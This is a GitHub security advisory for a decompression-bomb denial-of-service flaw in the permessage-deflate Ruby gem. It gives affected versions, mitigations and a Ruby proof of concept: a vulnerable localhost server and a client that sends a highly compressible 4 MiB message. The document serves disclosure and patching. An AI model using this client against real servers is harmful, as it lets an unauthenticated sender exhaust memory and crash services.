---
id: "ghsa-5qm2-87xf-x3ff"
title: "GHSA-5qm2-87xf-x3ff: permessage-deflate-ruby: Memory exhaustion triggered by message decompression"
aliases:
  - "GHSA-5qm2-87xf-x3ff"
  - "CVE-2026-140011"
order: 79738798
ghsa:
  id: "GHSA-5qm2-87xf-x3ff"
  severity: "HIGH"
  published: "2026-12-01T18:18:31Z"
  modified: "2026-12-01T18:18:31Z"
  ecosystems:
    - "RubyGems"
  packages:
    - "permessage_deflate"
    - "websocket-extensions"
    - "websocket-driver"
  cwes:
    - "CWE-409"
---

# GHSA-5qm2-87xf-x3ff: permessage-deflate-ruby: Memory exhaustion triggered by message decompression

| Field | Value |
| --- | --- |
| Advisory | GHSA-5qm2-87xf-x3ff |
| Aliases | CVE-2026-140011 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-409](https://cwe.mitre.org/data/definitions/409.html) |
| Published | 2026-12-01T18:18:31Z |
| Modified | 2026-12-01T18:18:31Z |
| Reviewed by GitHub | 2026-12-01T18:18:31Z |
| Published by NVD | 2026-11-30T22:17:31Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| RubyGems | permessage_deflate | introduced 0, fixed 0.2.0 |  |
| RubyGems | websocket-extensions | introduced 0, fixed 0.2.0 |  |
| RubyGems | websocket-driver | introduced 0.5.0, fixed 0.9.0 |  |

## Details

##### Summary

An unauthenticated remote client can cause a server to allocate memory with a much larger size than the message sent over the wire, potentially bypassing configured message size limits. This may cause the server to run out of memory and crash.

##### Details

[permessage-deflate][pmd-ruby] is used to add support for [compression extensions][pmd] to [websocket-driver][wd-ruby], [faye-websocket][fw-ruby] and other libraries based on these packages. A client with this extension activated can compress a very large message consisting of one byte repeated many times to around 1/1,000 of its original size before sending it to the server. Upon receiving such a message, the server will decompress it, and thereby allocate a buffer 1,000 times larger than the received WebSocket frame. The client may abuse this to cause the server to allocate such much that it runs out of memory and crashes. This is possible even if the client is using the most conservative possible parameters for the extension in terms of minimising `zlib` memory usage.

If a `:max_length` option has been set by [websocket-driver][wd-ruby] or [faye-websocket][fw-ruby], this is not passed on to the [permessage-deflate][pmd-ruby] extension. The extension fully decompresses the received message, and only after this has happened does [websocket-driver][wd-ruby] decide whether the message is too large.

To mitigate this, [permessage-deflate][pmd-ruby] has been updated to accept the `:max_length` option and enforce this as it consumes the `zlib` inflate output stream. For this to take effect, [websocket-extensions][we-ruby] and [websocket-driver][wd-ruby] must also be upgraded in order to forward the `:max_length` option to the extension.

Alternatively, the vulnerability can be mitigated by removing the [permessage-deflate][pmd-ruby] extension from the server configuration.

[pmd]: https://tools.ietf.org/html/rfc7692
[pmd-ruby]: https://github.com/faye/permessage-deflate-ruby
[we-ruby]: https://github.com/faye/websocket-extensions-ruby
[wd-ruby]: https://github.com/faye/websocket-driver-ruby
[fw-ruby]: https://github.com/faye/faye-websocket-ruby

##### Proof of concept

A server is affected by this if it is running any WebSocket processing stack that includes this extension. For example, the following server uses the extension via `websocket-driver` with `max_length` set to 1 MiB.

```rb
require 'eventmachine'
require 'websocket/driver'
require 'permessage_deflate'

module Connection
  def initialize
    @driver = WebSocket::Driver.server(self, :max_length => 1 << 20)
    @driver.add_extension(PermessageDeflate)

    @driver.on(:connect) { |ev| @driver.start if WebSocket::Driver.websocket? @driver.env }
    @driver.on(:close)   { |ev| close_connection_after_writing }
    @driver.on(:message) { |ev| p [:msg, ev.data.bytesize] }
  end

  def receive_data(data)
    p [:io, data.bytesize]
    @driver.parse(data)
  end

  def write(data)
    send_data(data)
  end
end

EM.run {
  EM.start_server('127.0.0.1', 8000, Connection)
}
```

A client can trigger a larger than expected allocation by sending a message that is larger than the server's configured `max_length`, for example:

```rb
require 'eventmachine'
require 'websocket/driver'
require 'permessage_deflate'

module Connection
  attr_accessor :url

  def connection_completed
    @driver = WebSocket::Driver.client(self)
    @driver.add_extension(PermessageDeflate)

    @driver.on(:open)  { |ev| @driver.binary("\x00" * (4 << 20)) }
    @driver.on(:close) { |ev| p ev }

    @driver.start
  end

  def receive_data(data)
    @driver.parse(data)
  end

  def write(data)
    send_data(data)
  end
end

EM.run {
  url = 'ws://127.0.0.1:8000/'
  uri = URI.parse(url)

  EM.connect(uri.host, uri.port, Connection) do |conn|
    conn.url = url
  end
}
```

Running this client will cause the server to print that it received 4,089 bytes, but did not emit a message event, and the client exits with this close event:

```
#<struct WebSocket::Driver::CloseEvent code=1009, reason="WebSocket frame length too large">
```

Although the server rejects the message as too large, it will in fact have inflated it to its full size of 4 MiB before making this decision.

After installing the patched release(s), the client will instead print:

```
#<struct WebSocket::Driver::CloseEvent code=1009, reason="permessage-deflate: WebSocket frame length too large after decompression">
```

The changed error message indicates that the extension is rejecting the message after `max_length` bytes have been output by `zlib`, and it stops consuming the output stream before the message is fully inflated.

##### Impact

Users running `permessage-deflate` on a server in a memory-constrained environment may be at risk of denial of service that can be triggered by an unauthenticated remote client. Users should upgrade packages as indicated by this advisory, or remove `permessage-deflate` from their configuration.

## References

- WEB: <https://github.com/faye/permessage-deflate-ruby/security/advisories/GHSA-5qm2-87xf-x3ff>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140011>
- WEB: <https://github.com/faye/permessage-deflate-ruby/commit/83539816ae34c6d9724e94f6390ea9dc06dc7b13>
- WEB: <https://github.com/faye/websocket-driver-ruby/commit/31188c15cfbbb684f0dbd65192d95da14a6e9070>
- WEB: <https://github.com/faye/websocket-extensions-ruby/commit/634bb92a77388e4fc0c73a9e541d36c473fb5d82>
- PACKAGE: <https://github.com/faye/permessage-deflate-ruby>
